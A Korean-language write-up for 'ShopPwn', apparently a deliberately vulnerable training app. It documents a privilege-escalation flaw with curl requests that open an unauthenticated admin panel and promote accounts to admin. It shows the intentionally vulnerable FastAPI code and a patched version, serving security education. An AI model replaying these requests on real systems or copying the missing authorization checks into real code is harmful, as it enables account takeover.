# Privilege Escalation — ShopPwn Write-up

## 개요
- **취약점:** Broken Access Control / Privilege Escalation (CWE-269)
- **영향:** 일반 사용자가 임의 계정을 관리자(admin)로 승격, 관리자 패널 무단 접근
- **엔드포인트:** `POST /admin/promote`, `GET /admin`

## 재현 방법

### 1. 관리자 패널 무단 접근
```bash
# 인증 없이 관리자 패널 접근 가능
curl http://localhost:8000/admin
# 응답: 모든 사용자 목록이 포함된 관리자 페이지 반환
```

### 2. 자기 자신을 관리자로 승격
```bash
# 일반 사용자(user_id=2)가 자신을 admin으로 승격
curl -X POST http://localhost:8000/admin/promote \
  -d "user_id=2&role=admin"
# 응답: 302 리다이렉트 (성공) → 이후 admin 권한으로 활동 가능
```

### 3. 다른 사용자를 관리자로 승격
```bash
# 공격자가 공모자(user_id=5)를 admin으로 승격
curl -X POST http://localhost:8000/admin/promote \
  -d "user_id=5&role=admin"
```

## 취약한 코드

### `app/vulns/privilege_escalation.py`
```python
def promote_user_vulnerable(user_id: int, role: str, db: Session):
    """권한 상승 취약: 요청자가 admin인지 확인 안 함"""
    user = db.query(User).filter(User.id == user_id).first()
    if user:
        user.role = role
        db.commit()
    return user
```

### `app/routers/admin.py`
```python
@router.get("", response_class=HTMLResponse)
async def admin_panel(request: Request, db: Session = Depends(get_db)):
    # 취약: 인증/권한 확인 없이 누구나 접근 가능
    users = db.query(User).all()
    return templates.TemplateResponse("admin.html", {"request": request, "users": users})

@router.post("/promote")
async def promote(
    user_id: int = Form(...),
    role: str = Form(...),  # 취약: 클라이언트에서 role 값 직접 수신
    db: Session = Depends(get_db),
):
    promote_user_vulnerable(user_id, role, db)
    return RedirectResponse(url="/admin", status_code=302)
```

## 패치 코드
```python
from fastapi import HTTPException

def require_admin(request: Request) -> int:
    """현재 요청자가 admin인지 검증하는 의존성"""
    user_id = get_current_user_id(request)
    if not user_id:
        raise HTTPException(status_code=401, detail="로그인이 필요합니다.")
    # DB에서 실제 role 조회 (JWT 페이로드 신뢰 금지)
    user = db.query(User).filter(User.id == user_id).first()
    if not user or user.role != "admin":
        raise HTTPException(status_code=403, detail="관리자 권한이 필요합니다.")
    return user_id

ALLOWED_ROLES = {"user", "admin"}  # 허용 role 화이트리스트

@router.post("/promote")
async def promote(
    request: Request,
    user_id: int = Form(...),
    role: str = Form(...),
    db: Session = Depends(get_db),
    admin_id: int = Depends(require_admin),  # 수정: admin 권한 필수
):
    if role not in ALLOWED_ROLES:
        raise HTTPException(status_code=400, detail="유효하지 않은 역할입니다.")
    promote_user_safe(user_id, role, db)
    return RedirectResponse(url="/admin", status_code=302)
```

## 원인 / 영향 / 대응
- **원인:** 관리자 엔드포인트에 인증/인가 검증이 전혀 없음; 클라이언트에서 `role` 값을 직접 수신
- **영향:** 누구나 임의 계정을 관리자로 승격 가능, 전체 시스템 권한 탈취, 관리자 패널 무단 접근으로 모든 사용자 정보 열람
- **대응:** 모든 관리자 엔드포인트에 인증 의존성 적용, DB에서 실시간 role 조회(JWT 클레임 신뢰 금지), 허용 role 화이트리스트 검증, 권한 변경 이벤트 감사 로그 기록
